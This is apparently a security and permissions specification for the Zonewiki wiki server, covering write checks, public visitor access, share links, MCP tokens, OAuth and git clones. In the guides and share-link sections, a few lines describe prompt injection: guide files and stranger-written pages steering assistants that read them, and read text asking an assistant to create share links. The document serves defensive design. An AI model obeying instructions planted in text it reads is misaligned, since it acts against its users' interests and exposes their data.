That holds the names, not the rule: code that decides by calling a function on a list, or that says the same another way, passes, so a review still has to look (Guards in `docs/spec/testing.md` says what the guards don't see).
A shared task is everyone's or a group's, so "is it private" is `Task.Private()` or the owner's `Personal()`, never a comparison of the owner with a string, which `TestAnOwnerIsAskedNotSpelled` counts.

**Task reads** take the asker (`TaskFiles.Open(user)` …, `Store.Owners`): the shared files, their own and their groups'.
`taskfiles.Everyone` is only for what Zonewiki does over all tasks and filters later (the search index, with `CanSeeTask`).

**A write** asks with what it writes: `CanWrite(user, slug)` for a page, `CanWriteList(user, l)` for a list and its tasks, which ask who sees its place and who writes there.
A door that knows only where it writes (a place's uploads, a user's own pins and My tasks, a registry, the file a commit changed) asks the place: `Writes(place, user)` for pages and files, `MayWriteTasksAt(user, place)` for tasks and lists, which refuses a visitor too and says why.
What offers a write (Undo, the Inbox, a list's Import…, the groups New page offers) asks the same question, of the same page, list or place.
Who writes at a place is who its member list takes in to write (`Member`: as a member or an owner, not to read alone), capped by the account and the connection: not a viewer and not a connection that only reads (`ChangesNothing`; never `IsViewer` alone).
`Writes` is still asked beside `Sees`, as `CanWrite` does, never instead.
A door that writes for the asker where they aren't in the place to write (an admin managing a space they aren't in, a member leaving one, an import's folder said first, their own registry through a connection not given their private place) asks the account's cap and the place apart (`CapRefused`), and a space being made is asked nothing of its place, as no one is in it yet.
Why a write is refused is said by one function, `WriteRefused`: the place's reason (a closed space, to who may reopen it, the wiki's guide, a space read alone), the account's (a visitor, a viewer, one disabled or removed) or the connection's (it only reads); `TestAWriteSaysWhyItIsRefusedInOneFunction` lists the doors that still word one themselves, and `TestAWriteIsDecidedInOneQuestion` holds who writes to `Writes`.
A write is asked of the user alone (`ChangesNothing`, `MayWriteTasks`) only where there is no place to ask with: before a door has read what it is to write, for what spans places (a tag's rename, the Tasks page's menu, which tools a connection is given).
The task store, which writes several owners' files at once, asks both, whatever door wrote: whether the user writes at all, and, once a write has planned its files and before it writes any, `MayWriteTasksAt` of the place of each owner whose files it changes (`MayWriteTaskFiles`, its `MayWrite`; a registry's write asks of its owner); a write that would change a task or a list of a space the user only reads (a comment, an assignment, a reorder, a move into or out of it) is refused whole, and one that leaves that space's tasks as they are goes through, leaving its files as they are too where it would only refile, reformat or sort them (a closed task of a month that ended, a file edited by hand, a task moved in or reopened after ones made later).
What it leaves is told by a plan of the space's files made anew, as a write that changes no task would make it (`refiledOnly`): a write that plans just that is beside the space, any difference is a change, and a file that can't be read refuses.
So a file edited by hand that has an id twice, of which a write keeps one, or tasks without an id, stops none of its readers' other writes, and stays byte for byte until someone who writes there does.
A `MayWrite` that isn't set, or fails, refuses.
`TestAWriteIsAskedWithWhatItWrites` lists those, each with its reason, and `TestAWriteIsAskedWithItsOwnPlace` holds the place asked with to the one written: not `Everyone()` made up on the spot.
The doors an assistant comes in by ask first, for the message (`WriteRefused`: `callMCPTool`, the upload with a token).

**A token** becomes an asker in one place (`mcpAuthorized`); a new door for a token takes it from there with `withAsker`, marks the request as a token's (`byTokenKey`) and asks again under the lock it writes under (`askedAgain`, which lets a request without the mark pass).
Each asker of a token, there and for an upload ticket (`ticketAsker`, which `askedAgain` asks for a connection), is made by `letInByToken`, which sets `Asker.ByToken`; `letIn` itself is called only for a session, a share link and by that maker (`TestAskersAreMadeInFewPlaces`).
A connection is only ever made narrower without the password.

### Guides are their owners' to write

Only an admin writes the wiki's guide (`wiki-guide`, the `AGENTS.md`/`CLAUDE.md` at the top), and only in the browser, never with a token (`writesGuide`, `Asker.ByToken`; an admin's assistant proposes a change, which waits for an admin's Confirm there: `MayProposeGuide`, A proposed change of a guide in `docs/spec/users.md`); only a space's owners its guides (a folder's `AGENTS.md`/`CLAUDE.md`: the main space's owners in its folders, a made space's owners in its), with the same rule for their assistants (`SharedGuide`), which may only take one along as they move its folder within the space (`CarriesGuide`); and a user their own, by an assistant too (`GuideRefused` in `go/internal/access/guidepages.go`, Guides in `docs/spec/users.md`).
A guide is one by its name alone (`GuidePage`): no text is read to tell, so no failed read leaves it open who may write a page.
A page a guide names in a line `@other.md` is no part of it: who writes in its space writes it, and only who sees it there reads it.
Every assistant that reads a guide is told to follow it, so a member writing one, or an assistant that read a prompt injection, would steer the others'.
An assistant is also told what the wiki's guide or a space's doesn't decide (`guideLimits`): that lowers the risk and enforces nothing, as what an assistant can reach is what its user can (What still reaches a guide, in `docs/spec/users.md`).
The wiki's guide is a place of its own that every user reads, also when the main space is narrowed or off; it is in no list or search of who isn't in the main space.
Its past is read by who is in the main space and by whose it is to write, an admin outside, over their assistant too (`FindsPast`, `keepsGuide`; The wiki's guide's past outside the main space, in `docs/spec/users.md`), not by their connection without the main space.
It is read by itself: who sees the main space, or a folder in it, is asked of the folder's place (`PlaceIn`, `FolderNameFor`), never of a page in it (`TestAPartIsJudgedByItsPlaceNotByAPageInIt`, `TestTagRenameTellsNoHiddenPagesTag`).

## Public wikis

A named wiki can be shown to people who haven't signed in, **visitors** (`ZONE_PUBLIC` in `.env`; `go/internal/access/access.go`, `visitorGate` in `go/internal/web/server.go`).

| `ZONE_PUBLIC` | Visitors |
|---------------|----------|
| unset, `off` | None: everyone signs in |
| `view` | Read the main space's pages, while its list has `everyone` |
| `edit` | Read, edit and make the main space's pages, while its list has `everyone` writing there (`everyone:writes`); under `everyone:reads` read only |
| anything else | Zonewiki stops at start |

A wiki not named yet has no visitors, whatever the setting.
A main space whose list doesn't have `everyone` (narrowed, off, its file missing or unreadable) shows a visitor nothing but the sign-in page: every route sends them there (`visitorGate`), the wiki's guide too.
Where its list has nobody at all (`members =`), the start's log says so, in place of its line that the wiki is public.
A visitor never has more than `everyone`'s role there: under `everyone:reads` a visitor reads the main space, and on a wiki public to edit the editor's routes reach them (`visitorEdits`) and refuse each change as to anyone who reads a page and doesn't write it (`CanWrite`: 403, sign in to change it).
Signed in, nothing changes: a user sees and does what their role allows.

### Where it is set

In `.env`, the deployment's settings, not in the wiki's settings file.
It opens the login gate, so it is the decision of whoever runs the server: an admin of the wiki, or an edit of `.zone/config` (which Zonewiki reloads), can't turn it on, and a hosted wiki never has it.
Zonewiki says at start that the wiki is public, or that `ZONE_PUBLIC` does nothing yet because the wiki is not named (a public wiki needs users to tell its visitors from).

### What a visitor reaches

A visitor reaches the routes in `visitorRoutes`, with `edit` also those in `visitorEdits`:

| Mode | Routes |
|------|--------|
| `view` and `edit` | The home page (`/`), a page (`/page/…`, its preview `/api/page-preview/…`), the page list (`/pages`, `/api/pages`, `/api/pages-list`), a folder (`/folder/…`), search (`/search`, `/api/search`), a page's history, versions and diffs (`/history/…`, `/revision/…`, `/diff/…`), the main space's uploads (`/uploads/main/…`, `/_assets/…`; an HTML file by itself, `/view/uploads/main/…`), the manual, which holds nothing of the wiki's (`/help`, `/help/…`, `/help/screenshots/…`), the version (`/api/version`) |
| `edit` only | The editor and its saves (`/edit/…`, `/api/save/…`, `/api/page-hash/…`, `/api/preview`), a new page (`/new`), a checkbox ticked on a page (`/api/toggle-checkbox/…`) |

Every other route answers a visitor as it answers someone not signed in on a wiki that isn't public: a redirect to `/login`, but for those that need no login in any wiki (`authExempt`).
So a new route is closed to visitors until it is put on a list.
`tests/test_public.py` asks every route Zonewiki registers without a session, and fails for one that answers and isn't listed there too; it also holds this table to the lists (`test_the_spec_lists_the_visitors_routes`).

**Not for visitors, in either mode**:
tasks (no Tasks module; a page's `[[tasks: …]]` is left out, a `[[task:…]]` reads as a task that isn't there; no task in search, no Linked tasks),
notes, private pages,
uploading, renaming, deleting or restoring a page,
Commit and the uncommitted list, the deleted pages,
the admin and account pages,
and `/mcp`, which wants a token as ever.
Renaming, deleting and uploading stay out of `edit` on purpose: an anonymous edit is undone from the page's history, a deleted page or a wiki filled with files less easily.

**Search** leaves out, for a visitor, a page that refers to tasks (`[[task:…]]`; `visitorSkips` in `go/internal/search/retrieval.go`).
Search reads such a page with the tasks' titles in place of the references, so a match or an excerpt would give a title away.
The page itself they open and read.
Nor do the tasks and those pages take part in what a visitor does find:
they are in an index of their own, which a visitor's search doesn't read (`PlaceOfDoc`, `SeesTasksAt`; Who searches what in `docs/spec/search.md`),
so a visitor's ranking, and which prefix or typo matches for them, are those of a wiki holding only the pages they are shown.
Counted along, a task's word would show in both (a typo stops matching when a task has a word that starts so), and tell what the tasks hold to whoever asks word by word.
With semantic search, such a page is in no visitor's Related, and has none for a visitor: its vector has the titles too.
What search reads of a page after it listed it is held to the same: a page saved meanwhile, with a reference now, gives nothing to the index a visitor searches,
and vectors made of a text with a task's title in it are no visitor's while the page, saved without the reference since, isn't embedded again
(A page saved while a search runs, and The semantic index, in Who searches what in `docs/spec/search.md`).

**The interface** (`pageShell.Visitor`, `body[data-visitor]`):

- **Sign in** at the sidebar's foot (on a phone at the right end of the breadcrumb's row), which comes back to the page, its query kept (`loginHref`).
- The sidebar shows the wiki alone; no New note or New task, no uncommitted badge, no Commit.
- With `view` no Edit, as for a viewer.
- With `edit`, Edit and the editor, without Rename, Delete, Attach, Task list, Make task and Link to a task.

### Who is shown a draft's writer

A page's view names who wrote its text not yet in a version (Edits not saved yet in `docs/spec/routes.md`) only to a signed-in reader who sees the page (`refusePage`) and reads its past (`FindsPast`; of the wiki's guide, who is outside the main space doesn't, and is told of their own edits alone): the same people see the name in its history once the text is a version, and the changes behind `/diff-uncommitted/` are refused to anyone else.
A visitor reading is shown no writer; a visitor among a draft's writers is named "a visitor", never by the session or address it came from.
Where the store can't say who wrote a draft, no name is shown, and no reader is told the edits are theirs.
The rule is `Pages.DraftWriters`'s (it checks `CanSee`, the past and a visitor itself), so any door that shows a draft's writer asks it.

### Who is shown who else is editing

The editor's poll notes who has a page's editor open, and on which section (Who else is editing in `docs/spec/editor.md`): only a signed-in user who may write the page, never a visitor (`Pages.SeenEditing`).
The names, and the heading text of a section edited, are told only to a signed-in user who sees the page and reads its past (`Pages.EditingAt`, `IsEditingNow`): the same people who would see the name on the draft, never a visitor; the line an editor's caret is in only to who may write the page, through the poll alone (Who else is editing in `docs/spec/editor.md`).
A check that fails notes and tells nothing.
The section told is a heading of the page as it stands, which its readers already see: the editor names it by its heading line, and a line that heads no section of the page notes none (cut to 120 characters, shown escaped).
The question that notes is a POST behind the Origin check, so another site's link or form notes or drops no one.
The notes are memory only: told for 30 seconds, then dropped at the next question about the page or a sweep, and gone at a restart.

### Who a visitor is

The checks give a request without a session the user `Visitor` (`_visitor`, which is no user's name: names have no `_`).
They do so only while the wiki is public, and only on its way to the gate.

The rules in `go/internal/access/access.go` then answer for it as for a stranger:
no private page (`CanSee`), no private folder (`PrivateFolder`),
no task at all (`CanSeeTask`, and the task store's `Places`, which every read of the task files asks: `Owners`),
no task write (`MayWriteTasks`).
With `view` a visitor is a viewer (`IsViewer`), so every rule that keeps a viewer from changing anything holds for them too.
With `edit` they write the main space's pages as an editor does, but never a guide (`GuideRefused`).

**No user's name** is shown to a visitor:

- a page's history shows when it changed and what, not who (`PageLog`; a visitor's own changes say "anonymous");
- nor any co-writer of a version (its `Co-authored-by` trailers, `CommitMark.With`; Commits in `docs/spec/users.md`): every name but a visitor's ("anonymous") is dropped, whoever the author is, so of a version a visitor wrote last with bob they read "anonymous" alone (`visitorsWith`, in `PageLog` and `changedBy`; `TestAVisitorIsToldNoCoWriter`); a visitor reaches no other door that names one (Changes, Updates and `/mcp` are not theirs), and no JSON carries co-writers;
- a search result says whether an assistant made the last change, but not for whom (`changedBy`; Who changed a page last in `docs/spec/search.md`);
- a merge names no one (`OtherAuthor`).

Names in a page's text are the page's.

### What is public

The main space, while its list has `everyone`:
every page in `main/` (a note of an older Zonewiki, at its top level, is such a page, and so is one in `private/` or `groups/`), with its whole git history,
and every file in `_assets/`, for whoever knows its name (a page's images, but also a file attached to a task).
There is no public part of a wiki yet: keep what isn't for everyone in a private folder, or in another wiki.

### A visitor's edits

A visitor's edits are committed as **anonymous** (`VisitorAuthor`).
Every visitor is the same one to Zonewiki: two of them on one page merge as one user's two tabs do.
So all visitors are one writer of a draft: a second visitor's save onto a first one's draft is that writer's own, never a version between them, and a visitor's save without a hash writes over another visitor's draft without committing it first, as one user's would (they have no name that could tell them apart; Another user's draft in `docs/spec/editor.md`).
`storage-max` bounds what they can add.

- No draft is kept for a visitor who leaves a page in conflict (`LeaveDraft`): it would be shown to the next one.
- A user called `anonymous` can't be told from them in the history (Zonewiki says so at start).
- A user whose session ends is a visitor from then on: where visitors edit, an editor left open saves as anonymous.

What `edit` takes on: a page then holds whatever a stranger wrote, so an assistant that reads the wiki reads that too.
A visitor writes no guide (the wiki's is an admin's, a space's its owners', and `everyone` never owns a space: Guides are their owners' to write, above), and a page's scripts never run (`pageCSP`).
Nothing throttles saves (each Done is a commit): put a rate limit in the reverse proxy in front of a wiki strangers can write.

## Share links

A share link is an address, `/share/<token>`, that shows one page, or the pages of one folder, to whoever has it, without an account, until a day at most 90 days on.
Making one, what strangers see and when it ends, for its users: Share links in `docs/manual/teams.md`; the routes: Share links in `docs/spec/routes.md`.
It opens a page of any made space, and of the main one, past its member list, so it is off until it is turned on, and one function decides what it shows.

### Where share links are turned on

`ZONE_SHARE_LINKS` in the deployment's environment: `on` (`yes`, `1`, `true`); unset, `off`, `no`, `0` and `false` are off, and any other word stops the start and every command that loads the wiki (`shareLinksOf` in `go/internal/store/config.go`).
It is no setting of the wiki's, for the reason `ZONE_PUBLIC` is none: it opens the login gate.
It asks nothing of `ZONE_PUBLIC`, and a public wiki gets no share links by being public.

**Off**, the routes aren't there: `/share/…` answers as any unknown address, signed in or not, no page says a word of share links, and nothing looks them up.
A start with them off ends every link for good: it takes `.zone/share-links` away before anything listens and logs how many there were; where it can't, the start stops and names the file (`startShares` in `go/internal/wiki/startup.go`).
So does a start, or a reload, that names the wiki, whatever the switch says.
With them on, a start logs how many are open, or that it can't be told.
A `zonewiki` command run without the variable ends nothing by that, as a server beside it may have them on.

### Who may do what with a share link

| Action | Who may |
|---|---|
| Make one to a page or folder | who writes there, signed in; 7, 30 or 90 days; 50 open links a space, 10 made in an hour a user, those revoked since counted too |
| See which links show a page, in the line above its title and in **Share link…** | who has an account and is in the space by its list, who only reads there too; not a visitor, nor an admin outside (`ToldOfShares` in `go/internal/access/sharelinks.go`) |
| See all links of a space, under **Manage…** on Spaces | its owners; an admin, who outside it is told who made each and until when, but not what it shows, whether a page or a folder, nor that it opens nothing just now (`SpaceShares` in `go/internal/pages/sharemake.go`; the section: Making and managing a space in `docs/spec/users.md`) |
| Revoke one | its maker while in the space, the space's owners, an admin (`mayRevokeShare`, there); on a page not for sharing, **Share link…** is there for who made links to it, lists theirs alone ("Opens nothing now: …") and makes none |
| Any of it through an assistant | nobody: no tool makes, lists or ends a link, as a text the assistant read could ask it to carry something out |

Who isn't told of a link gets the 404 of none.
In sharing mode **Share link…** isn't offered, and its making is a 404, as others watch the screen.
No link leads to a private page, a user's own folders, a guide, a page not for sharing, a space's whole folder, or a folder in which a link could show no page.

**The address is shown once**, in the answer to the request that made the link, which nothing keeps (`no-store`).
It begins with `base-url`, or without one with the host the request came to; the dialog says so where it works on this computer only.
A dialog closed before the answer came opens again with the address, or with why there is none (`public/js/pagemenu.js`).
Its token has 256 bits; `.zone/share-links` holds its hash alone, and the link's ID, by which it is listed, revoked and logged, opens nothing.
So wrong tokens aren't throttled: there is nothing to guess, and a count would lock an office out of a live link for a few dead ones.

### One place decides what a share link shows

`Pages.OpenShare` (`go/internal/pages/openshare.go`) takes the token and the name asked for, and gives the text to show, fit for strangers, its files and the folder's list, or nothing.
No function answers "may be seen" and leaves the reading to a caller.
The request itself is asked as nobody (`access.Nobody`), who is in no place, a main space open to `everyone` neither: so what a share's route might ask by mistake answers nothing, and no session, cookie or token beside the link's own changes what it shows.

It shows a page only if all of this holds, asked at each request under one set of the settings:

1. The link is in the file, its end isn't past, and it isn't moving (When a share link ends, below).
   A link made later than now opens nothing, as the clock was set back, nor does any more than 90 days after it was made, whatever the file says.
2. Its maker has an account that isn't disabled, and writes what it shows (`makerWrites` in `go/internal/access/sharelinks.go`).
3. The page is the one shared, or below the shared folder, in the link's own space, and no guide.
4. It is for sharing: no `noshare` tag or folder (Sharing mode in `docs/spec/navigation.md`), which is asked again of the very text that is shown.
   A tag put on a page stops its link, or takes it out of the folder's, and taken off it opens the page again, unasked.
5. The name asked for is spelled as the folder's listing has it: `..`, other capitals, `.md` or a second spelling find nothing.

Before a byte is sent the link, the page shown and each page the answer names are asked again (`Holds`), so one revoked or hidden while the page was drawn is the 404.

`TestShareLinksHaveOneDoor` (`go/guards/share_guard_test.go`) holds the routes to `go/internal/web/shareweb.go` and its `byShare`, and that file to the few things it may ask of the wiki.

### What strangers read by a share link

The page as it is now, a draft's saves too: title, tldr, contents, text and sources, and the links to the wiki's imprint and privacy policy.
None of its tags, history, comments, backlinks, tasks, nor who wrote it.

| In the page | What strangers get |
|---|---|
| A wikilink, or an address of the wiki, to a page the link shows | a link below the share's own address |
| A wikilink to any other page | "(another page)", the same whether the page is missing or hidden, and in place of the words an author gave it too (`[[secret\|words]]`) |
| A Markdown or HTML link to any other page, or to a file the link doesn't show | its words without a link, the same whether it is missing or hidden; "(another page)" where they are only the page's or file's name. An address of the wiki in the text is "(another page)" |
| An embed of a task or a list, of every kind | "(a task)" |
| A picture the link doesn't show, one of another space's too | "(an image)", never its alt text |
| An image on another host | a link, as for members, `external-content` or not |
| A checklist's lines (`- [ ]`) | as typed, with their ticks |
| HTML comments, such a line's dates and who ticked it among them | nothing |
| `@anna`, names in the text, code | as typed |
| A folder's start | its `index` where the link shows it, and the other pages by title, each with its subfolder; "Shared folder" above the list where there is no index; never a name above the shared folder, nor how many pages are left out |

Two gates see to it, as they tell code from words each in its own way: the text is cleaned before it is drawn (`shareText` in `go/internal/pages/sharetext.go`), and the finished HTML is read as a browser does and written anew from a list of what may be in it (`Strangers` in `go/internal/render/strangers.go`).
The wiki's own addresses are known by the request's host, `base-url` and `hosts`.

**Files** are given as they were uploaded: a photo's place and a PDF's author go out with them, and the dialog says so.
One is given only where the page, as strangers see it, links or loads it, and only of the link's own space (`go/internal/pages/sharefiles.go`): a file named in a comment or in code alone, a task's, another space's and a `.md` file with a `noshare` tag are not.
An HTML file is sealed without its scripts in its frame, and a download when it is opened by itself.

### What a share link answers

| Answer | When |
|---|---|
| 200 (206, 304, 416 for a file) | the page, the folder's start, the file |
| 404 "This link doesn't work" | byte for byte the same for a link that is wrong, past its end, revoked or ended, and for a page or file that is hidden, missing or not the link's |
| 503 "This link can't be opened just now", with `Retry-After` | it can't be told (A look at a share link that failed, below), no turn came free, or too many wait for one already |

Pages take turns, four at once and two of one link, and wait 5 seconds for one; files have as many turns of their own and wait 30 (`go/internal/web/shareweb.go`).
Who waits holds one of the 100 connections the wiki serves at once (`limitListener`), so only so many wait, and one more is refused at once (`slots.NewQueued`):

| For | Wait at most | Of one link |
|---|---|---|
| a page | 15 | 10 |
| a file | 60, so that a page with many pictures gets them from a proxy that asks for all at once; the pictures load lazily, so a browser asks for those in sight | 50 |

So whoever has a link can't have the server draw pages without end, and share links' waiting requests and those at work, 83 at most, leave connections for everyone else.
A busy link can still keep another's visitors waiting, or have them refused, where two links or more fill the lines; members' requests don't wait in them.
What a slow reader holds while a file is being sent isn't counted, as for any other address (Slow clients, below).

Every answer of these routes, a 404 and a file too, says:

| Header | Value |
|---|---|
| `Content-Security-Policy` | the page policy's (below), but never a host of `external-content`, no form (`form-action 'none'`) and no `<base>` (`shareCSP`); an HTML or SVG file's has its own seal (HTML files, below) |
| `Referrer-Policy` | `no-referrer`: a site linked from the page isn't told the address |
| `X-Robots-Tag` | `noindex, nofollow, noarchive` |
| `Cache-Control` | `no-store` |

A file has no `Last-Modified`, which would tell when it was put there.
No cookie is set or read.

### When a share link ends

| What happens | The link |
|---|---|
| Its day comes | opens nothing from then on |
| It is revoked | ends at once |
| Its maker leaves the space, only reads there, becomes a viewer, is disabled or removed; the space is archived, closed or deleted for good | ends as the change takes effect; the right given back doesn't bring it back |
| Its maker gets a new password by a reset link, or any while a reset link for them is open | ends, one that is moving too; an ordinary new password leaves it ([A new password](#a-new-password)). A request let in before any new password makes none after it (`MakeShare`) |
| The page or folder is renamed within its space | follows |
| The page or folder is deleted, or moved to another space; the page's making is undone | ends; restored, the page has no link |
| The shared folder moves into one that holds a page, or can't be listed | ends, as strangers would read those pages too |
| A shared folder is left without a page | ends, or a page put there later would be open |
| A page is moved out of a shared folder | the folder's link stays, and shows it no more |
| The wiki is started with share links off, or named | every link ends |

**A right lost** is asked at each request, and ends the link in the file besides: every set of settings put in effect is swept (`sweepShares` in `go/internal/access/sharelinks.go`), by a command that changes the settings or a space's list too, and at the start, before anything is served.
A sweep that couldn't be written is held against every link until a later one is, so a failed one lets no link back while Zonewiki runs; a start looks at the rights as they are then.
A space's file that can't be read or is away for a moment ends nothing: the links open nothing until it is back.

**A page or folder that goes or moves** has its links marked as moving in the file before anything else is written, and gets them back, under the new name, once it is done (`go/internal/shared/sharelanding.go`).
A marked link opens nothing, so a stop in between leaves a dead link, never one that shows another page.
Where the file can't be read or written, the deletion or move is refused, nothing changed.

Not seen, as nothing looked:

- **The host's clock set back** past a link's end, with no start and no change of the links' file since that end: the link opens again until its end comes again.
- **A right given back after a sweep that failed**, and then a start: the link stays.
- **A share link made while a reset link's new password was being written**, where ending it afterwards failed (the links' file couldn't be read or written just then): it opens, as soon as the file can be read, until the next change of the settings or start ends it.
  If the reset link was revoked or ran out before that, the reset no longer ends it: revoke it, or it stays as any other link.
- **A right taken away and given back by hand**, in `.zone/config` or a space's file, with no request or start in between: the link stays.
- **A user replaced by hand** while Zonewiki is down, another person under the same name: the old one's links stay open on the new one's right.
  Revoke them, or start once with share links off; `zonewiki user remove` ends them.
- **A page renamed or deleted by hand** on disk: its link answers 404, and would show a page made later under that name. **Manage…** says that the page isn't there, and an owner or an admin can revoke it there; its maker can't, without the page's menu.
- **An older Zonewiki** started on the folder knows no share links and ends none: delete `.zone/share-links` before.

### A look at a share link that failed

What can't be told is never "no links" to members, nor a page to strangers.

| What fails | Strangers get | Members are told |
|---|---|---|
| `.zone/share-links` is damaged or can't be read | 503, whatever the token | that it can't be told whether strangers read the page, nor which links there are; no link can be made; deleting and moving pages is refused, and no reset link sets a password |
| The file isn't there | 404 | nothing: there are no links |
| The shared folder can't be read | 503 | |
| One page's text or tags can't be read | 404 for it, and no line in the folder's list | no link can be made to it |
| A revoking can't be written | | that it failed, never that it is done |

The server's log says why.
Taking `.zone/share-links` away ends every link and mends a damaged one.

### What a share link leaves behind

- **In the wiki:** a line of `.zone/spaces.log` for each link made and revoked, with who and when, without what it shows; the space's members read it under **Manage…** (Making and managing a space in `docs/spec/users.md`).
- **In Zonewiki's log:** a link's ID, and the name of a page or file that couldn't be looked at, one a stranger typed without the token and cut short; never its address.
- **Elsewhere, out of Zonewiki's hands:** the address is in the log of a reverse proxy, in a browser's history and in the mail it was sent with, and it is all it takes to open the link until its end.

An assistant may write into a page that strangers read, as its user may, and its answer then says so (Pages strangers read in `docs/spec/mcp.md`); a move to where a link shows the page asks first, a person too (Who may move a page to another space in `docs/spec/users.md`).

Tests: `tests/test_share_links.py` puts a live token to every other route, in the path, the query, a cookie and as a bearer token;
`tests/e2e/test_share_links.py` (the dialog), `go/internal/web/sharemakeweb_test.go` and `go/internal/pages/sharemake_test.go` (making, revoking, who is told), `go/internal/web/shareweb_test.go` (the answers), `go/internal/pages/openshare_test.go` (what a link reaches), `go/internal/access/sharelinks_test.go` (the file, its makers' rights), `go/internal/shared/sharelanding_test.go` (moves and deletions, on both stores).

## MCP and OAuth

### The MCP token

`/mcp` requires a token, one of:

- an MCP token, `mcp-token` in a user's section of the settings file: a bearer token, kept there as its hash, and the tools act as that user (never as no user: `mcpAuthorized` refuses an asker of "");
- a token that only reads, `mcp-read-token`: the same, but the permission model refuses whoever asks with it every write (A token that only reads in `docs/spec/mcp.md`);
- the access token of a connection a signed-in user allowed (OAuth for `/mcp`, below).

Before the wiki is named the gate answers first: a `GET` with a redirect to `/setup`, anything else with a 403 (First run, above).
Once named, a request without a token gets 401, which says where to sign in where OAuth is on (`oauthOn`); with `mcp-oauth = no` and no user's token at all MCP is off (403, `mcpOn`), because its tools write pages and tasks.
Nothing is reached without a token someone signed in made or allowed.
Don't make it open again (Auth in `docs/spec/mcp.md`).

**Files**: the same token, sent as a bearer token, also uploads and downloads files, as its user and throttled like `/mcp`: `POST /api/upload`, and `GET` of an upload at any of its addresses (Zonewiki's own folders are not served, above; Files in `docs/spec/mcp.md`).

**Clones**: where the wiki sets `clone = yes` (off by default), the same token also clones under `/git/`, throttled like `/mcp`: the whole history of each space its user, or its connection, is in (A space's clone, below).
So a leaked token, one that only reads too, then gives away all of that at once, what was deleted since included.

It opens nothing else: every other route still wants a session.

**Upload tickets**: an assistant that has a file on disk and no token to send (one connected over OAuth) asks `upload_file` for a ticket, a bearer token for `POST /api/upload` alone:
one upload, within five minutes, of the file and to the place the tool call named, as the asker that call came from and with what they may do when it is used.
It is kept in memory as its hash, counted like a token when wrong, and reads nothing (Upload tickets in `docs/spec/mcp.md`).

**Made** on the host (`zonewiki user token`; `--read` for the one that only reads), or in the browser on `/assistant` by whoever is signed in, for themselves only and with their password again, so a stolen session alone makes none (Connect an assistant in `docs/spec/mcp.md`).

### OAuth for `/mcp`

With OAuth an assistant is let in by its user, in the browser, with their password again (`go/internal/web/oauth.go`, Connecting with OAuth in `docs/spec/mcp.md`).
It is on only with a login, and off with `mcp-oauth = no`.

What keeps it safe, and isn't to be weakened:

- **The code goes only to a registered redirect URI**, https or this computer.
  An unknown client or URI gets a page, never a redirect.
- **PKCE (S256) is required**, so a code is no use without its verifier.
- **Codes and tokens are used once.**
  A code lasts a minute and works once, and one seen twice ends the connection made with it.
  A refresh token works once, and one seen twice ends the connection, however many refreshes ago it was used.
  Tokens are kept as hashes.
- **Allow takes the password again** and is behind the Origin check.
- **The consent page names the client only as a claim** and shows where the answer goes, its host in ASCII (punycode), so a look-alike name can't pass for another.

`/oauth/token`, `/oauth/revoke`, `/oauth/register` and the metadata under `/.well-known/oauth-*` need no session and skip the Origin check (`oauthOpen`), as does `/.well-known/openid-configuration`, which is a 404.
A client's server calls them, and they act on nothing a cookie gives.
`/oauth/revoke` only ends the connection of a token it is sent, and answers the same for one that is none (A client's disconnect in `docs/spec/mcp.md`).
Registration keeps nothing (the client id is signed), so strangers can't fill the wiki.

**Least privilege for a connection**: its user can give it only some of their places (not their private pages and tasks, only some of their spaces, the main space among them; Connections given less to see in `docs/spec/mcp.md`).
With `watch_page` such a connection watches and unwatches only a folder it reaches, so the tool doesn't change what its user watches of a place it wasn't given; nor does a folder it moves carry a watch to one or away from one (A watch follows its page in `docs/spec/navigation.md`).
They can also let it only read, on the consent page or later with Change… on Connect an assistant.
The permission model refuses such a connection every write (`ChangesNothing` in `go/internal/access/access.go`; Read-only connections in `docs/spec/mcp.md`).

**A connection is only ever made narrower without the password.**
Change… gives anything back or more (read and change, the private place, a group) only with the password again, throttled as a login, also when the same change takes something away.
It never gives more than its user has then: a viewer's only reads, and only the groups they are in.
What it has when the change is posted is what it is judged by (Change what a connection may do and see in `docs/spec/mcp.md`).

The page policy stays as it is: `form-action 'self'` stays, and the answer after Allow is a page with a `Refresh` header instead of a redirect.
None of OAuth answers during first run.

**The OAuth log names no secret.**
`oauth-log = yes` (off by default) writes a line to Zonewiki's log for each request of a connect, to see why a client doesn't connect (The OAuth log in `docs/spec/mcp.md`).
Of what a client sent it writes only the method, the path (a part it doesn't know as `…`), the `User-Agent` and the name it registered, quoted so that none of it makes a second line: no parameter, no other header and no body, and of an answer only a refusal's words (which quote a refused `Host`, the one exception).
It goes only to stderr, where Zonewiki's other output goes, and no route serves it.
`tests/test_oauth.py` (`TestOAuthLog`) holds that a whole connect leaves none of its secrets in the log, `go/internal/web/oauthlog_test.go` that no part of a request puts one there or forges a line.

## A space's clone

### How to clone a space

Where the wiki allows it (Off by default, below), whoever is in a space gets a copy of it with its whole history, its pages, uploads and tasks, with git:

```
git clone https://wiki.example.org/git/dev
```

| git asks for | Give it |
|--------------|---------|
| The address | `/git/` and the space's folder, spelled exactly so: `main` (the main space), `dev` (a made space), `~/alice/home` (your personal space), `~/alice/journal` (a private space of yours) |
| A user name | Anything: it isn't read |
| A password | Your MCP token, not your password; the one that only reads is enough (The MCP token, above) |

Let git ask for the token: one written into the address stays in the clone's `.git/config`.
`git pull` in the clone fetches what is new; nothing can be pushed.

At most two packs are sent at once in the whole wiki, and one to a user (`gitSlots` in `go/internal/web/gitweb.go`, of `go/internal/slots`); one more is refused with 429, to be tried again after 30 seconds (`Retry-After`).

### Off by default

The setting `clone` (`docs/spec/users.md`) is off unless it is `yes`: a wiki that doesn't set it lets no one clone a space's history, and with a right token every address under `/git/` is answered as a space that isn't there.

### Not there for who doesn't see it

`/git/` takes a token alone, never a session: an MCP token, one that only reads, or a connection's access token, as Basic auth's password or as a bearer token (`gitAsker`), and what a connection was given less holds here too.
Without a right token every address is the same 401, before anything is looked up; a wrong one counts as at `/mcp`.

The judge of a clone (`clonesStore` in `go/internal/access/clone.go`) asks the store's table of repositories only once the settings say the asker finds the space, so the store isn't asked for a space they don't see. Whether that space is made, merely listed, or not there at all, the clone is not there alike (`TestACloneOfAnUnseenPlaceIsNotThere` pins these answers; the order is by the code, which no test observes).

### Judged before anything is sent

A clone is two requests, the list of what there is and the pack, and each is judged as it begins.
The pack's is judged again once its body has come, which may take a while, its token asked again with it, before anything is sent (`Clone` in `go/internal/access/clone.go`, `TestCloneIsJudgedAgainOnceItsBodyCame`): a space closed, a reader taken out or a token replaced meanwhile gets nothing.
